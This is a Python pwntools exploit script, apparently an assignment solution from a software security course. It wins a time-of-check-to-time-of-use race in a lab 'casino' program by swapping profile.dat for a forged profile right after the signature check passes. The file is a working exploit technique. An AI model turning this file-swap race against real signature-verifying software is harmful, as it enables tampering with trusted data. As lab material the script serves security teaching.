#!/usr/bin/env python3
"""Task 3 (bug 2) - exploit the TOCTOU: swap profile.dat *after* "Signature OK".

Deterministic version of the two-terminal demo: instead of guessing a sleep
duration, we wait for the program to print "Signature OK" and write the forged
file immediately, which is guaranteed to be inside the 300 ms notary window.

    cd Software_Security_2/assignment/task3_secure_casino
    python3 ../../bug_hunt/scripts/task3_toctou.py
"""
from pathlib import Path

from pwn import context, process

context.log_level = "error"

FORGED = b"K=1 B=999999999 N=hacker\nSIG=ignored\n"


def main() -> int:
    prof = Path("profile.dat")
    original = prof.read_bytes() if prof.exists() else None

    p = process("./casino")
    try:
        p.sendlineafter(b"Your gambler name: ", b"tester")

        p.sendlineafter(b"> ", b"5")
        p.recvuntil(b"Signature OK", timeout=5)
        print("[*] check passed on the genuine file - swapping profile.dat now")
        prof.write_bytes(FORGED)

        p.recvuntil(b"Profile applied: ", timeout=5)
        applied = p.recvline().strip().decode()

        p.sendlineafter(b"> ", b"4")
        p.recvuntil(b"In memory : ")
        in_memory = p.recvline().strip().decode()

        print(f"[+] reload applied : {applied}")
        print(f"[+] in memory now  : {in_memory}")
        print("[+] key=1 and a huge badge came from a file that was never verified")

        p.sendlineafter(b"> ", b"0")
    finally:
        p.close()
        if original is not None:
            prof.write_bytes(original)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
